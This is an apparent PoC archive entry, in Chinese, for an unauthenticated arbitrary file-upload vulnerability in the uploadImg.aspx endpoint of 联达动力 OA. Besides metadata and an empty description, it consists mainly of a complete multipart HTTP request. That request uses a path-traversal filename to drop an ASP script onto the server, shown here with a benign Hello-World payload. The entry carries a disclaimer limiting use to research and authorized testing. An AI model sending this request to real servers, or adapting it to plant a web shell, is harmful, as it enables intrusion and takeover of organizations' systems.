---
title: 联达动力 OA uploadImg.aspx 未授权 文件上传限制不当漏洞
cve: ''
severity: 严重
type: ''
vendor: ''
product: 联达动力OA
published: '2024-10-30'
poc: Public
language: http
source: https://poc.shuziguanxing.com/#/publicIssueInfo#issueId=13197
biupoc_url: https://poc.biu.life/ti/0rGj8SUgYuaAXIgUnonsViBNjduEV4YisogG9MwI-ALe-RkjH94owujVsiyUOAy3TiwOLCvUU_oJzavSmV28sAWpCsIYPtJXittt1GuU_oFq3jTn3xk7z-euimAvzcAhzps
references: []
---

# 联达动力 OA uploadImg.aspx 未授权 文件上传限制不当漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0rGj8SUgYuaAXIgUnonsViBNjduEV4YisogG9MwI-ALe-RkjH94owujVsiyUOAy3TiwOLCvUU_oJzavSmV28sAWpCsIYPtJXittt1GuU_oFq3jTn3xk7z-euimAvzcAhzps) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **影响产品**：联达动力OA
- **收录日期**：2024-10-30
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```http
POST /Dept_Portal/uploadImg.aspx HTTP/1.1
Host: 
Accept: text/html, image/gif, image/jpeg, *; q=.2, */*; q=.2
Accept-Encoding: gzip, deflate
Connection: keep-alive
Content-Length: 272
Content-Type: multipart/form-data; boundary=00content0boundary00
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.36

--00content0boundary00
Content-Disposition: form-data; name="DesignId"

1
--00content0boundary00
Content-Disposition: form-data; name="Filedata"; filename="../../../../b11.asp"
Content-Type: image/png

<% Response.Write("Hello, World") %>
--00content0boundary00--
```

独立文件：[`pocs/2024/2024_联达动力-oa-uploadimg-aspx-未授权-文件上传限制不当漏洞.http`](../../pocs/2024/2024_联达动力-oa-uploadimg-aspx-未授权-文件上传限制不当漏洞.http)


## 参考链接

- 来源：https://poc.shuziguanxing.com/#/publicIssueInfo#issueId=13197
- 无
